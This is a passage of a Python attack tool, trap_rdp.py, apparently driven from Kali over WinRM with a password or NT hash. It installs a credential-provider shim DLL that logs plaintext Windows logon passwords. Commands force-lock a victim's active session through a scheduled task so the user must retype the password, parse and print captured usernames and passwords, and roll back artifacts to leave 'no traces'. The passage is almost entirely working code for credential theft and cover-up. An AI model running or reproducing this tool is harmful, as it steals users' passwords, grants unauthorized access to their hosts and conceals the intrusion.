                   "session is not enough) or lock a session with cp-force",
                   "read the logons: cp-log")
        if nla != '?' and not nla_off:
            final("TRAP INSTALLED, BUT NLA IS ON - THE TRAP WILL NOT SEE THE CREDENTIALS "
                  "(rc=0).")
        elif warns:
            final(f"TRAP INSTALLED WITH {warns} WARNING{'S' if warns != 1 else ''} (rc=0). "
                  "See the [!] lines above.")
        else:
            final("TRAP INSTALLED (rc=0). Next: wait for a new logon, then cp-log.")
        return 0

    except KeyboardInterrupt:
        trap_interrupted()
        raise



# --- cp-rollback ---------------------------------------------------------------

def rollback_interrupted():
    """Ctrl+C after the task start: remove the task, the script and the report. The
    shim and the backups are not touched: the trap may still be installed."""
    emit()
    warning("Interrupted: removing task HealthChk, the script and the report of the rollback.",
            "The shim, the backups and cp.log stay: the trap may still be installed.")
    left, state = host_cleanup(remove=OWN_ROLLBACK, tasks=ARTIFACT_TASKS)
    block('Cleaned up by this tool')
    for item in own_cleanup(left, state, OWN_ROLLBACK, NAMES_ROLLBACK):
        check(*item)
    next_steps("the state of the key is not confirmed: run cp-rollback")


def rollback_failed(reason, nested=False):
    """The rollback did not reach its own check. Only our own files are removed; the
    shim and the backups stay: the trap may still be installed and without them the
    logon screen would break. nested - see cp_rollback()."""
    failure(reason + ". The state of the host is unknown.",
            "This tool removes only its own files: the shim and the backups stay.")
    remove, tasks = OWN_ROLLBACK, ARTIFACT_TASKS
    left, state = host_cleanup(remove=remove, tasks=tasks)
    block('Cleaned up by this tool')
    for item in own_cleanup(left, state, remove, NAMES_ROLLBACK):
        check(*item)
    if not nested:
        next_steps("run cp-rollback again - it is safe at any time")
        final("ROLLBACK NOT DONE (rc=1). The key may still be replaced: run cp-rollback again.")
    return 1


def rollback_checks(exp, now, left, tasks, holders, lines, before, cert):
    """The checks after the rollback, each as an item (mark, label, text).

    lines - the report of the script; before - artifacts seen by our own check before
    the cleanup (None = it was not read); cert - occurrences of the tool certificate
    (None = not read). Returns (items, failed, unchecked)."""
    report = parse_report(lines)
    items = []

    def add(mark, label, text):
        items.append((mark, label, text))

    value = now['value']
    kind = norm_kind(now['kind'])
    bad, unread, dacl = [], [], ''
    if value is None:
        unread.append('value: not read')
    elif value.lower() != exp['value'].lower():
        bad.append(f"value: {value} - expected {exp['value']} ({exp['source']})")
    elif exp['forced']:
        bad.append(f"value: {value} - factory value instead of the backup: the DLL of "
                   "cp_real.txt is missing on the host")
    elif exp['third']:
        bad.append(f"value: {value} - a third-party provider, the rollback does not touch it")
    if kind is None:
        unread.append('type: not read')
    elif kind != exp['kind']:
        bad.append(f"type: {kind} - expected {exp['kind']}")
    if not now['owner']:
        unread.append('owner: not read')
    elif not same_owner(now['owner'], exp['owner']):
        bad.append(f"owner: {now['owner']} - expected {exp['owner']}")
    aces = sddl_aces(now['sddl'])
    if aces is None:
        unread.append('DACL: not read')
    elif not exp['acl_read']:
        unread.append('DACL: the backup cp_acl_backup.txt was not read - unknown whether to '
                      'restore it or to repair')
    elif exp['aces'] is None:
        unread.append('DACL: the state before the run was not read - nothing to compare the '
                      'result with')
    elif aces == exp['aces']:
        if not exp['repair']:
            dacl = f"DACL matches the backup ({len(aces)} entries)"
        elif aces == exp['before_aces']:
            dacl = f"DACL unchanged - no install signature, the SYSTEM entries are in place " \
                   f"({len(aces)} entries)"
        else:
            dacl = f"DACL repaired as expected - the install signature is dropped, SYSTEM " \
                   f"has its plain and inheritable read entries ({len(aces)} entries)"
    else:
        extra = sorted(aces - exp['aces'])
        lacking = sorted(exp['aces'] - aces)
        text = "DACL: differs from the " + ("expected point repair" if exp['repair'] else "backup")
        if extra:
            text += "; extra: " + ", ".join(extra)
        if lacking:
            text += "; missing: " + ", ".join(lacking)
        if ACE_SYSTEM_READ in lacking:
            text += " - SYSTEM has no plain read entry (A;;KR;;;SY)"
        if ACE_SYSTEM_READ_INHERIT in lacking:
            text += " - SYSTEM has no inheritable entry"
        bad.append(text)
    if bad:
        add('-', 'key', 'NOT restored: ' + '; '.join(bad))
    elif unread:
        add('!', 'key', 'not confirmed: ' + '; '.join(unread))
    elif exp['untouched']:
        add('+', 'key', f"value, type and owner not changed - no trap on the host, the "
              f"backups were leftovers of an older cycle; {dacl}")
    else:
        add('+', 'key', f"value, type and owner as expected; {dacl}")
    if left is None:
        # our own check was not read - show at least what is known: what was there before
        # the cleanup and what the script says it left
        extra = ''
        if before is not None:
            extra += "; before the cleanup there were: " + (", ".join(before) or "none")
        if 'files left' in report:
            kept = report_files_left(report)
            extra += ("; the report of the script lists: " + ", ".join(kept)) if kept \
                else "; the report of the script says: files left: none"
        add('!', 'files', 'not read' + extra + ' - check Temp and System32 by hand '
              '(dir /b C:\\Windows\\Temp)')
    elif not left:
        add('+', 'files', f"nothing left: {len(ARTIFACT_FILES)} known file names of the tool "
              "checked")
    else:
        add('-', 'files', f"{plural(len(left), 'file')} of the tool still on the host - see "
              "\"Left on the host\"")
    present = [task for task, on in tasks.items() if on]
    if present:
        add('-', 'tasks', ', '.join(present) + ' still there - delete them: '
              'schtasks /delete /tn <name> /f')
    elif any(on is None for on in tasks.values()):
        add('!', 'tasks', 'not checked - schtasks /query /tn HealthChk')
    else:
        add('+', 'tasks', 'HealthChk, SysLock: none')
    # Holders of cplog2.dll: our own tasklist and, if it was not read or sees nobody
    # already, the 'holders:' line of the report.
    report_holders = parse_report_holders(lines)
    seen = left if left is not None else before        # what is known about the files
    gone = seen is not None and SHIM_DLL not in seen
    tail = ' - the DLL cannot be deleted while the logon or lock screen is open'
    if gone:
        add('+', 'shim', 'deleted, no process holds it')
    elif holders:
        add('-', 'shim', 'still loaded: ' + ', '.join(holders) + f' holds {SHIM_DLL}' + tail)
    elif report_holders:
        source = 'reported by the script' if holders is None \
            else 'reported by the script; our own tasklist does not see it anymore'
        add('-', 'shim', 'still loaded: ' + ', '.join(report_holders) + f' - {source}' + tail)
    elif holders is None or seen is None:
        add('!', 'shim', 'not checked - tasklist /m cplog2.dll')
    else:
        add('+', 'shim', 'not loaded by any process')
    # The tool certificate: both stores are checked ourselves - 'cert: removed' of the
    # report is not taken for granted.
    if cert is None:
        add('!', 'certificate', f'not checked - look into Root and TrustedPublisher '
              f'(thumbprint {TOOL_CERT})')
    elif cert:
        add('-', 'certificate', f'still there: {cert} in Root / TrustedPublisher - retry '
              'cp-rollback or remove it by hand')
    else:
        add('+', 'certificate', 'not in Root, not in TrustedPublisher')
    # The own check does not see NLA and the legacy keys - only the script knows their
    # state. FAIL keys value/acl/task and the files left are already named by their own
    # items above; everything else in the report is a separate problem.
    # Exceptions: 'value: FAIL' with the value itself not flagged (the script did not
    # change the key, e.g. the target DLL is missing) and 'cert: FAIL' with clean stores.
    failed = [key for key, text in report.items() if (text or '').strip().upper() == 'FAIL']
    covered = ('acl', 'task') + (('value',) if bad else ()) + (('cert',) if cert == 0 else ())
    fail_keys = sorted(key for key in failed if key not in covered)
    m = re.search(r'\d+', report.get('problems') or '')
    stated = int(m.group()) if m else 0
    kept = report_files_left(report)
    explained = len(failed) + len(kept) + (1 if exp['third'] else 0)
    result = (report.get('result') or '').upper()
    if fail_keys or stated > explained or result not in ('OK', 'INCOMPLETE'):
        detail = ['FAIL - ' + key for key in fail_keys]
        detail += [line.split(':', 1)[1].strip() for line in report_problems(lines)]
        add('-', 'host script', 'reports other problems: '
              + '; '.join(detail or [f'result {result or "?"}']))
    elif result == 'OK' and not stated:
        nla = (report.get('nla') or '').strip().lower()
        legacy = (report.get('legacy keys') or '').strip().lower()
        add('+', 'host script', 'OK, 0 problems ('
              + ('NLA untouched' if nla in ('', 'untouched')
                 else 'NLA restored from cp_nla_backup.txt' if nla == 'restored'
                 else f'NLA: {nla}')
              + ', CAPI2 log untouched, '
              + ('no keys of earlier versions left' if legacy in ('', 'ok')
                 else f'keys of earlier versions: {legacy}') + ')')
    else:
        add('i', 'host script', f"{result or '?'}, {plural(stated, 'problem')} - covered by the items "
              "above")
    failed = sum(1 for item in items if item[0] == '-')
    unchecked = sum(1 for item in items if item[0] == '!')
    return items, failed, unchecked


def cp_rollback(nested=False):
    """The rollback as SYSTEM by the task HealthChk, then the own check. nested - run by
    cp-trap after a failed check: no header line, no "Next" block and no last line of its
    own (the run of cp-trap ends with the last line)."""
    if not os.path.isfile(os.path.join(SCRIPTS_DIR, 'cp_rollback_all.ps1')):
        die("a file of the tool is missing on Kali: "
            + os.path.join(SCRIPTS_DIR, 'cp_rollback_all.ps1'), 1)
    started = time.time()
    if not nested:
        head('cp-rollback')

    def last(msg):
        """The last line - only when this run is not nested in cp-trap."""
        if not nested:
            final(msg)
    status('reading the provider key, the backups and the files of the tool')
    out = winrm([REG_QUERY_INPROC, PS_KEY_ACL, PS_BACKUPS, ps_files(ARTIFACT_FILES), PS_HOLDER])
    cur = parse_key_state(out)
    backups = parse_backups(out)
    found = parse_files(out, list(ARTIFACT_FILES))
    holders = parse_holders(out)
    print_key_snapshot(cur)
    dbg("parsed backups: " + backups_line(backups))
    dbg("parsed files: " + ('not read' if found is None else
          ', '.join(base(path) for path in found) or 'none of the known names')
        + '; holders of the shim: '
        + (', '.join(holders) if holders else ('not read' if holders is None else 'none')))
    if cur['value'] is None:
        gap()
        failure("The provider key was not read: no connection to the host, or no right to "
                "read it.", "Nothing was changed.")
        if not nested:
            next_steps("check the connection and the account (it must be a local administrator "
                       "of the host), then retry: cp-rollback")
        last("ROLLBACK NOT STARTED (rc=1). Nothing was changed.")
        return 1
    # The trap is on the host when the key points at the shim or any cplog*.dll lies on
    # disk. Only while it exists the backups change the key.
    if is_trap_value(cur['value']):
        trap = True
    elif found is None:
        trap = True      # files not read: the shim may lie there - the trap counts as installed
    else:
        trap = bool(set(found) & set(CPLOG_DLLS))
    dbg("decision: " + ("the trap counts as installed - the backups decide what the key will be"
                         if trap else "no trap on the host - the key is not changed"))
    exp = expected_state(backups, cur, trap)
    dbg(f"parsed: the key is expected as {show(exp['value'])} {exp['kind']}, owner {exp['owner']}")
    if exp['repair']:
        source = exp['source'] + '; owner and DACL by point repair (no usable backup)'
    else:
        source = exp['source'] + '; owner and DACL from the backups'

    # Known before anything is changed - printed now, so that it is read first.
    caught = None
    if found is None:
        warning("The files of the tool were not read: whether the shim is on disk is "
                "unknown - the trap counts as installed, the backups apply")
    elif CP_LOG in found:
        caught = loot_count()            # read-only: the number of password entries in cp.log
        warning(f"LOOT: {CP_LOG} holds "
                + (plural(caught, 'captured logon') if caught is not None
                   else 'an unknown number of captured logons')
                + ". cp-rollback DELETES this file.",
                "Not read yet? Press Ctrl+C now and run cp-log.")
    if holders:
        warning(f"The shim is still loaded: {', '.join(holders)} holds {SHIM_DLL}.",
                "The DLL cannot be deleted while that logon or lock screen is open: the "
                "rollback will report it as incomplete.")

    status('uploading the rollback script')
    if not upload('cp_rollback_all.ps1', 'C:/Windows/Temp/cp_rollback_all.ps1'):
        failure("The rollback script did not arrive on the host. Nothing was changed.")
        left, _ = host_cleanup(remove=(ROLLBACK_SCRIPT,), verify=(ROLLBACK_SCRIPT,))
        block('Cleaned up by this tool')
        if left is None:
            check('!', 'own file', f'not read - check by hand: {ROLLBACK_SCRIPT}')
        elif left:
            check('-', 'own file', f'still in Temp: {ROLLBACK_SCRIPT}')
        else:
            check('+', 'own file', f'deleted: {NAMES_ROLLBACK[1]}')
        if not nested:
            next_steps("retry cp-rollback")
        last("ROLLBACK NOT STARTED (rc=1). Host: nothing was changed.")
        return 1

    try:
        status('rolling back as SYSTEM by the task HealthChk')
        if parse_files(winrm([ps_remove((ROLLBACK_REPORT,), (ROLLBACK_REPORT,))]),
                       [ROLLBACK_REPORT]) != []:
            return rollback_failed("The old rollback report in Temp is not deleted", nested)
        out = winrm([SCHTASKS_ROLLBACK])
        dbg(f"{grep_count(out, 'SUCCESS') + grep_count(out, 'УСПЕШНО')} of 2 confirmations "
            "of the task HealthChk")
        lines = wait_report(ROLLBACK_REPORT)
        if lines is None:
            show_task_info('HealthChk')
            return rollback_failed(f"No report of the rollback within {REPORT_WAIT} s: the task "
                                   "did not run, or the script died before it wrote the report",
                                   nested)
        if (parse_report(lines).get('result') or '').upper() == 'DRYRUN-OK':
            warning("The script ran in DryRun and changed nothing - the task must pass "
                    "-Mode Rollback")

        status('checking the result: key, files, tasks, the shim, the certificate')
        out = winrm([REG_QUERY_INPROC, PS_KEY_ACL, ps_files(ARTIFACT_FILES),
                     ps_tasks(ARTIFACT_TASKS), PS_HOLDER, PS_CERT])
        now = parse_key_state(out)
        left = parse_files(out, list(ARTIFACT_FILES))
        tasks = parse_tasks(out, list(ARTIFACT_TASKS))
        holders = parse_holders(out)
        cert = parse_cert(out)
        print_key_snapshot(now)
        dbg("parsed files: " + ('not read' if left is None else
              ', '.join(base(path) for path in left) or 'none of the known names')
            + '; tasks: ' + ', '.join(f"{task}={str(on).lower()}" for task, on in tasks.items())
            + '; holders of the shim: '
            + (', '.join(holders) if holders else ('not read' if holders is None else 'none'))
            + f"; certificate: {'not read' if cert is None else str(cert) + ' time(s)'}")
        status('cleaning up: the report and what the script did not delete itself')
        # Retention rules of the script: the file the key points at is not deleted; while
        # the trap is installed (the key at the shim or not read) the backups and cp.log stay.
        live = now['value'] is None or is_trap_value(now['value'])
        protected = retained_files(now['value'], left)
        if live:
            protected |= set(LIVE_TRAP_KEEP)
        dbg("decision: " + ("the trap is installed or not confirmed - the backups and cp.log stay"
                             if live else "no trap - every file of the tool is removed")
            + "; kept: " + (', '.join(base(path) for path in sorted(protected)) or 'nothing'))
        remove = [ROLLBACK_REPORT]
        for path in left or []:
            if path not in remove and path not in protected:
                remove.append(path)
        kill = [task for task, on in tasks.items() if on]
        if len(remove) > 1:
            dbg("decision: the script did not delete " + ", ".join(base(p) for p in remove[1:]) + " - deleting")
        if kill:
            dbg("decision: tasks left: " + ", ".join(kill) + " - deleting")
        before = left                      # what was there before the cleanup
        left, after = host_cleanup(remove=remove, tasks=kill)
        if kill:
            # the tasks are checked again after the deletion; otherwise the check of
            # this session holds (the cleanup did not touch them)
            tasks = after

        items, failed, unchecked = rollback_checks(exp, now, left, tasks, holders, lines,
                                                   before, cert)
        dbg("decision: " + ("every check passed - complete" if not failed and not unchecked
                            else f"{plural(failed, 'check')} failed, {plural(unchecked, 'item')} not "
                                 "checked - incomplete"))
        secs = round(time.time() - started)
        key_bad = any(item[0] == '-' and item[1] == 'key' for item in items)
        script_bad = any(item[0] == '-' and item[1] == 'host script' for item in items)
        present = [task for task, on in tasks.items() if on]
        what = []
        if left:
            what.append(f"{plural(len(left), 'file')} of the tool still on the host"
                        + (f", the shim is still loaded by {', '.join(holders)}" if holders
                           else ""))
        if present:
            what.append('a task of the tool is still there')
        if cert:
            what.append('the tool certificate is still there')
        if script_bad:
            what.append('the host script reports other problems')
        if unchecked:
            what.append(f"{plural(unchecked, 'item')} could not be checked")
        if not failed and not unchecked:
            title(f"ROLLBACK COMPLETE in {secs} s")
        elif key_bad:
            title(f"ROLLBACK INCOMPLETE in {secs} s: the key is NOT restored"
                  + (': ' + '; '.join(what) if what else ' - see the checks'))
        else:
            title(f"ROLLBACK INCOMPLETE in {secs} s: " + '; '.join(what))
        block('Provider key')
        kv('before', key_line(cur))
        kv('now', key_line(now))
        kv('source', source)
        block('Checks after the rollback')
        for item in items:
            check(*item)
        show_removed(found, left, caught, OWN_ROLLBACK)
        show_left(leftovers(left, live=live, holders=holders))
        gap()
        marked('i', 'The Windows event logs keep records of the run (Task Scheduler, '
               'PowerShell, RDP, WinRM).')
        if not failed and not unchecked:
            last("ROLLBACK COMPLETE - NO TRACES LEFT (rc=0).")
            return 0
        steps = []
        if holders:
            steps.append("close the logon or lock screen that holds the shim (the user "
                         "unlocks or logs off)")
        if key_bad:
            steps.append("run cp-rollback again and check the key by hand: " + REG_QUERY_INPROC)
        for task in present:
            steps.append(f"delete the task: schtasks /delete /tn {task} /f")
        if cert:
            steps.append("remove the tool certificate by hand from Root and "
                         f"TrustedPublisher (thumbprint {TOOL_CERT})")
        steps.append("run cp-rollback again: it removes what is left and ends with rc=0")
        if not nested:
            next_steps(*steps)
        short = []
        if left:
            short.append(f"{plural(len(left), 'file')} left" + (" - the shim is still loaded"
                                                        if holders else ""))
        if key_bad:
            short.append('the key is NOT restored')
        if present:
            short.append('a task is left')
        if cert:
            short.append('the certificate is left')
        if script_bad:
            short.append('the host script reports other problems')
        if unchecked:
            short.append(f"{plural(unchecked, 'item')} not checked")
        line = f"ROLLBACK INCOMPLETE: {', '.join(short[:2])} (rc=1)"
        line += ". Next: cp-rollback again." if len(line) + 29 <= WIDTH else "."
        last(line)
        return 1

    except KeyboardInterrupt:
        rollback_interrupted()
        raise


# --- cp-force, cp-log, sessions ------------------------------------------------

# quser without a table: "No User sessions present" / "No session exists for *"
NO_SESSIONS = re.compile(r'no (user )?sessions? (present|exists)|нет (пользовател|сеансов|'
                   r'пользовательских сеансов)', re.I)


def parse_sessions(out):
    """Sessions from the output of quser: rows (ID, user, session name, state, idle time,
    logon time). None = the table was not recognized (no header USERNAME)."""
    rows, header = [], False
    for ln in out.splitlines():
        parts = ln.split()
        if not parts:
            continue
        if 'USERNAME' in ln.upper() or 'ПОЛЬЗОВАТЕЛ' in ln.upper():
            header = True
        elif header and parts[1].isdigit() and len(parts) >= 6:
            rows.append((parts[1], parts[0], '', parts[2], parts[3], ' '.join(parts[4:6])))
        elif header and len(parts) >= 7 and parts[2].isdigit():
            rows.append((parts[2], parts[0], parts[1], parts[3], parts[4], ' '.join(parts[5:7])))
    return rows if header else None


def cp_force(target):
    """Lock the active session of the target user from inside: an interactive task
    SysLock runs rundll32 user32.dll,LockWorkStation as that user. The applications
    stay alive; on return the user sees the lock screen and must type the password."""
    name = target.rsplit('\\', 1)[-1].lower()
    started = time.time()
    head('cp-force', target)
    status('reading the sessions')
    out = winrm(['quser'])
    rows = parse_sessions(out) if CFG['rc'] == 0 else None
    if rows is None and CFG['rc'] == 0 and NO_SESSIONS.search(out):
        rows = []                         # quser: "No session exists for *"
    dbg("parsed sessions: " + sessions_line(rows))
    if rows is None:
        failure("The sessions were not read: no connection to the host, or the table of "
                "quser was not recognized. Nothing was changed.")
        next_steps("check the connection and look at the sessions: sessions")
        final("NOT DONE (rc=1). The sessions were not read - nothing was changed.")
        return 1
    found = next((row for row in rows if row[1].lower() == name), None)
    if found is None:
        dbg(f"decision: no session of {target} on the host - rc=1, nothing is changed")
        failure(f"NO SESSION of {target} on the host: nothing to lock. Nothing was changed.")
        next_steps("nothing to do: a new logon of this user through the logon screen is "
                   "caught by the trap anyway",
                   "the sessions on the host: sessions")
        final(f"NO SESSION OF {target} - NOTHING TO LOCK (rc=1). Nothing was changed.")
        return 1
    sid, user, _sname, state, _idle, _when = found
    if state.lower().startswith('disc') or state.lower().startswith('диск'):
        # LockWorkStation acts on a connected desktop only: on a Disc session the task
        # reports success, but nothing is locked.
        dbg(f"decision: session {sid} is {state} - rc=2, nothing is locked")
        warning("THE SESSION IS DISCONNECTED: there is nothing to lock. Nothing was changed.")
        block('Session')
        kv('user', f"{target} - found by the account name ({user}), session ID {sid}")
        kv('state', state)
        next_lines(f"lock the session when it is Active (the user is connected): "
                   f"cp-force {target}",
                   "or wait for a new logon of this user through the logon screen: the trap "
                   "catches it too",
                   f"or end the session (logoff {sid}): this closes the applications of the "
                   "user and forces a new logon")
        final("SESSION IS DISCONNECTED - NOT LOCKED (rc=2). Next: cp-force again when it is "
              "Active.")
        return 2

    dbg(f"decision: session {sid} of {target} is {state} - lock it by the task SysLock")
    status('locking the session by the task SysLock')
    out = winrm([
        'schtasks /create /tn SysLock /tr "rundll32.exe user32.dll,LockWorkStation" '
        f'/sc once /st 23:59 /ru {target} /it /f',
        'schtasks /run /tn SysLock',
        'schtasks /delete /tn SysLock /f',
    ])
    confirmed = grep_count(out, 'SUCCESS') + grep_count(out, 'УСПЕШНО')
    dbg(f"decision: {plural(confirmed, 'SUCCESS answer')} of the task SysLock, 2 needed - "
        + ("the session is locked" if confirmed >= 2 else "the lock is not confirmed"))
    if confirmed < 2:
        failure("The lock is not confirmed: the task SysLock gave too few answers.")
        next_steps("look at the session: sessions - and retry: cp-force (with --debug if it "
                   "fails again)")
        final("THE SESSION WAS NOT LOCKED (rc=1). Next: retry cp-force.")
        return 1
    title(f"SESSION LOCKED in {round(time.time() - started)} s")
    block('Session')
    kv('user', f"{target} - found by the account name ({user}), session ID {sid}")
    kv('state', f"{state} before the lock")
    kv('action', 'the task SysLock locked the session once as this user and was deleted')
    next_steps("on return the user types the password at the lock screen - read it: cp-log")
    final(f"SESSION OF {target} LOCKED (rc=0). Read the password on return: cp-log.")
    return 0


TYPED = 'typed at the screen'


def cp_log():
    """Summary of the captured logons. A state machine that does not depend on
    CP|ATTACH (the log may have been truncated while LogonUI was alive). typed /
    pass-submit - typed at the screen; a clean CAP|pass - auto-logon; an event is
    closed by the following domain/user. Typing without submitting is shown apart."""
    head('cp-log')
    status('reading the log of the shim')
    out = winrm(['type C:/Windows/Temp/cp.log'])
    if CFG['rc'] != 0:
        failure("The log was not read: no connection to the host.")
        final("LOG NOT READ (rc=1). No answer from the host - check the connection and retry.")
        return 1
    events = []
    attempts = []
    dom = usr = pwd = how = ts = None

    def emit_event():
        nonlocal dom, usr, pwd, how, ts
        if dom and usr and pwd:
            events.append((ts, dom, usr, how, pwd))
            dbg(f"  event: {ts} {dom}\\{usr} - {how}")
        elif pwd and how == TYPED:
            attempts.append((ts, pwd))
            dbg(f"  typing without submitting at {ts}: {len(pwd)} characters")
        dom = usr = pwd = how = ts = None

    for ln in out.splitlines():
        m = re.match(r'\[(\d\d:\d\d:\d\d)\]\s+CAP\|typed\|(.*)', ln)
        if m:
            val = m.group(2)
            if how == TYPED and pwd is not None and len(val) >= len(pwd):
                pwd, ts = val, m.group(1)          # the same typing continues
            else:
                emit_event()                       # the previous typing was dropped / finished
                pwd, how, ts = val, TYPED, m.group(1)
            continue
        m = re.match(r'\[(\d\d:\d\d:\d\d)\]\s+CAP\|pass-submit\|(.*)', ln)
        if m:
            if not (how == TYPED and pwd == m.group(2)):
                emit_event()
                pwd, how, ts = m.group(2), TYPED, m.group(1)
            continue
        m = re.match(r'\[(\d\d:\d\d:\d\d)\]\s+CAP\|domain\|(.*)', ln)
        if m:
            if usr and pwd:
                emit_event()
            dom = m.group(2).strip()
            continue
        m = re.match(r'\[(\d\d:\d\d:\d\d)\]\s+CAP\|user\|(.*)', ln)
        if m:
            usr = m.group(2).strip()          # the user comes first, then the event closes
            if dom and pwd:
                emit_event()
            continue
        m = re.match(r'\[(\d\d:\d\d:\d\d)\]\s+CAP\|pass\|(.*)', ln)
        if m:
            v = m.group(2)
            if v.startswith('@@D'):
                v = ''    # GetSerialization sentinel (the field is cleared; comes right
            # after pass-submit) - it does not make a second event
            if v and v != '<empty>' and how != TYPED:
                pwd, how, ts = v, 'auto-logon', m.group(1)
            if dom and usr and pwd:
                emit_event()
            continue
    emit_event()

    dbg(f"parsed: {plural(len(events), 'logon')}, {plural(len(attempts), 'typing attempt')}")
    if not events and not attempts:
        failure(f"NO CAPTURED LOGONS: {CP_LOG} is empty, or does not exist yet because the "
                "trap has not fired.")
        next_steps("install the trap: cp-trap",
                   "wait for a NEW logon through the logon screen (a reconnect of an existing "
                   "session is not enough)",
                   "read the logons: cp-log")
        final("NO LOGONS CAPTURED YET (rc=0). Next: cp-trap, then wait for a new logon.")
        return 0
    count = len(events)
    title(f"{count} LOGON{'S' if count != 1 else ''} CAPTURED in {CP_LOG} - the passwords are "
          "in plain text" if events else
          "0 LOGONS CAPTURED - only typing without submitting")
    if events:
        users = [f"{d}\\{u}" for _ts, d, u, _how, _pwd in events]
        w_user = max(4, max(len(user) for user in users))
        w_pwd = max(8, max(len(event[4]) for event in events))
        emit()
        emit(f"  {'TIME':<8}  {'USER':<{w_user}}  {'PASSWORD':<{w_pwd}}  HOW")
        for event, user in zip(events, users):
            emit(f"  {event[0]:<8}  {user:<{w_user}}  {event[4]:<{w_pwd}}  {event[3]}")
    if attempts:
        uniq = []
        for ts_, p in attempts:
            if not uniq or uniq[-1][1] != p:
                uniq.append((ts_, p))
        block('Typing without submitting (attempts or typos)')
        for ts_, p in uniq:
            emit(f'  {ts_}  "{p}"')
    if events:
        typed = sum(1 for event in events if event[3] == TYPED)
        parts = []
        if typed:
            parts.append(f"{typed} typed at the screen")
        if count - typed:
            parts.append(f"{count - typed} auto-logon")
        final(f"{count} LOGON{'S' if count != 1 else ''} CAPTURED: "
              f"{', '.join(parts).upper()} (rc=0).")
    else:
        final("0 LOGONS CAPTURED - ONLY TYPING WITHOUT SUBMITTING (rc=0).")
    return 0


def sessions():
    head('sessions')
    status('reading the sessions')
    out = winrm(['quser'])
    if CFG['rc'] != 0:
        failure("The sessions were not read: no connection to the host.")
        final("SESSIONS NOT READ (rc=1). No answer from the host - check the connection and "
              "retry.")
        return 1
    rows = parse_sessions(out)
    if rows is None and NO_SESSIONS.search(out):
        rows = []                             # quser: "No session exists for *"
    dbg("parsed sessions: " + sessions_line(rows))
    if rows is None:
        # the table of quser was not recognized (another language): show it as it came
        dbg("decision: the table of quser was not recognized - it is shown as it came")
        emit()
        for line in host_lines(out):
            emit(f"  {line}")
        marked('i', 'the table of quser was not recognized - it is shown as it came')
        final("SESSIONS LISTED (rc=0).")
        return 0
    if rows:
        domain = CFG['login'].rsplit('\\', 1)[0] + '\\' if '\\' in CFG['login'] else ''
        widths = [max(2, max(len(row[0]) for row in rows)), max(4, max(len(row[1]) for row in rows)),
                  max(7, max(len(row[2]) for row in rows)), max(5, max(len(row[3]) for row in rows)),
                  max(8, max(len(row[4]) for row in rows)), max(10, max(len(row[5]) for row in rows))]
        names = ('ID', 'USER', 'SESSION', 'STATE', 'IDLE TIME', 'LOGON TIME')
        emit('  ' + '  '.join(f"{text:<{width}}" for text, width in zip(names, widths))
             + '  cp-force')
        for row in rows:
            state = row[3].lower()
            hint = (f"cp-force {domain}{row[1]}" if state in ('active', 'активно')
                    else 'no - disconnected' if state == 'disc' else f"no - {row[3]}")
            emit('  ' + '  '.join(f"{text:<{width}}" for text, width in zip(row, widths)) + '  ' + hint)
    else:
        say("quser lists no session on the host.")
    emit()
    column('Active', 'the session is in use: cp-force locks it, the password is typed on '
           'return', 9)
    column('Disc', 'the session is disconnected: cp-force cannot lock it. The user reconnects '
           'without a password; only the end of the session forces a new logon', 9)
    count = len(rows)
    if not count:
        final("NO SESSIONS ON THE HOST (rc=0).")
        return 0
    active = sum(1 for row in rows if row[3].lower() in ('active', 'активно'))
    disc = sum(1 for row in rows if row[3].lower() in ('disc', 'диск'))
    text = f"{count} SESSION{'S' if count != 1 else ''}: {active} ACTIVE, {disc} DISCONNECTED"
    if count - active - disc:
        text += f", {count - active - disc} OTHER"
    final(text + " (rc=0).")
    return 0


# --- CLI -----------------------------------------------------------------------

class Parser(argparse.ArgumentParser):
    """argparse that reports an error through the last line of the tool."""

    def error(self, message):
        die(message)


def main(argv=None):
    parser = Parser(add_help=False, prog='trap_rdp.py')
    parser.add_argument('-h', '--host', dest='host')
    parser.add_argument('-u', '--user', dest='user')
    parser.add_argument('-p', '--password', dest='password')
    parser.add_argument('-d', '--domain', dest='domain', default='')
    parser.add_argument('--hash', dest='nthash')
    parser.add_argument('--timeout', type=int, default=120)
    parser.add_argument('--debug', action='store_true')
    parser.add_argument('--log-dir', dest='log_dir')
    parser.add_argument('--help', dest='help_flag', action='store_true')
    parser.add_argument('command', nargs='?', default='help')
    parser.add_argument('args', nargs=argparse.REMAINDER)
    args = parser.parse_args(argv)

    if args.help_flag or args.command == 'help':
        print(USAGE, end='')
        return 0
    if not args.host or not args.user or not (args.password or args.nthash):
        die("host, user and a secret are required (-p or --hash). Example:\n"
            "    python3 trap_rdp.py -h 10.0.0.5 -u ops -p 'P@ss' -d CORP sessions")
    if args.password and args.nthash:
        die("use either -p or --hash, not both")
    if args.timeout <= 0:
        die("--timeout must be positive")
    if args.nthash and not re.fullmatch(r'[0-9a-fA-F]{32}', args.nthash):
        die("--hash must be an NT hash of 32 hexadecimal digits")
    command, extra = args.command, args.args
    if command not in COMMANDS:
        die(f"unknown command: {command} (see --help)")
    if command == 'cp-force':
        if not extra:
            die("usage: cp-force DOMAIN\\user")
        CFG['argument'], extra = extra[0], extra[1:]
    if extra:
        # an option behind the command would be ignored without a word: it is an error
        die(f"unknown argument for {command}: {' '.join(extra)}"
            " - options go before the command")

    CFG['host'] = args.host
    CFG['login'] = f"{args.domain}\\{args.user}" if args.domain else args.user
    CFG['pw'] = args.password or ''
    CFG['nthash'] = (args.nthash or '').lower()
    CFG['timeout'] = args.timeout
    CFG['debug'] = args.debug
    CFG['command'] = command
    CFG['stats'].update(started=time.time(), sessions=0, commands=0, failed=0)
    if args.log_dir:
        log_start(args.log_dir, CFG['argument'])

    if command == 'cp-trap':
        return cp_trap()
    if command == 'cp-force':
        return cp_force(CFG['argument'])
    if command == 'cp-log':
        return cp_log()
    if command == 'cp-rollback':
        return cp_rollback()
    return sessions()


def run_crashed(exc):
    """A crash inside the tool: the last line is a contract, so it is printed here too;
    the traceback is shown by the transparent mode."""
    if CFG['debug']:
        dbg("crash - traceback:\n" + traceback.format_exc())
    if CFG['command'] in ('cp-trap', 'cp-rollback'):
        hint = "The state of the host is not confirmed: in doubt run cp-rollback."
    elif CFG['command'] == 'cp-force':
        hint = "The lock is not confirmed - look at the sessions: sessions."
    else:
        hint = "Nothing was changed on the host."
    final(f"TOOL ERROR (rc=1). {type(exc).__name__}: {' '.join(ascii_(exc).split())[:160] or 'no message'}. "
          f"{hint}" + ('' if CFG['debug'] else ' Run again with --debug.'))


if __name__ == '__main__':
    code = 2
    try:
        code = main()
    except SystemExit as stop:
